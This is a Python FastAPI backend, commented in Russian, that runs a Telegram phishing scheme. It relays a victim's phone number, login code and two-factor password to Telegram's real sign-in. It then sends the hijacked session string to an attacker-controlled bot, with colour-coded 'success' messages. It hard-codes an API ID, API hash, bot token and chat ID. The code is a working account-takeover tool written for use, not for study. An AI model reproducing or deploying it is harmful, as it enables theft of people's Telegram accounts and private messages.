from fastapi import FastAPI, Form
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse
import requests
from telethon import TelegramClient
from telethon.sessions import StringSession

app = FastAPI()

# ЖЕСТКИЕ НАСТРОЙКИ CORS
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=False, # Должно быть False, если origins = ["*"]
    allow_methods=["GET", "POST", "OPTIONS"],
    allow_headers=["*"],
)

API_ID = 37405327
API_HASH = "4d415e48b88baec3956776a563951213"
BOT_TOKEN = "8221318531:AAGJUhswG6G1HIKhZXMxgeKX5ccAVAOXnNA"
CHAT_ID = "9008389826"
sessions = {}

def send_bot(text):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": CHAT_ID, "text": text})
    except:
        pass

@app.post("/send_code")
async def send_code(phone: str = Form(...)):
    try:
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        result = await client.send_code_request(phone)
        sessions[phone] = {"client": client, "hash": result.phone_code_hash}
        send_bot(f"🔴 НОМЕР: {phone}")
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_code")
async def verify_code(phone: str = Form(...), code: str = Form(...)):
    try:
        client = sessions[phone]["client"]
        try:
            await client.sign_in(phone, code, phone_code_hash=sessions[phone]["hash"])
        except Exception as e:
            if "password" in str(e).lower():
                send_bot(f"🟡 НОМЕР: {phone}\n🔑 КОД: {code}\nТребуется 2FA.")
                return {"status": "2fa"}
            raise e
        session_str = client.session.save()
        send_bot(f"🟢 УСПЕХ! {phone}\n\nСессия:\n`{session_str}`")
        await client.disconnect()
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}

@app.post("/verify_pass")
async def verify_pass(phone: str = Form(...), password: str = Form(...)):
    try:
        client = sessions[phone]["client"]
        await client.sign_in(password=password)
        session_str = client.session.save()
        send_bot(f"🟢 УСПЕХ (2FA)! {phone}\n\nСессия:\n`{session_str}`")
        await client.disconnect()
        return {"status": "ok"}
    except Exception as e:
        return {"status": "error", "message": str(e)}
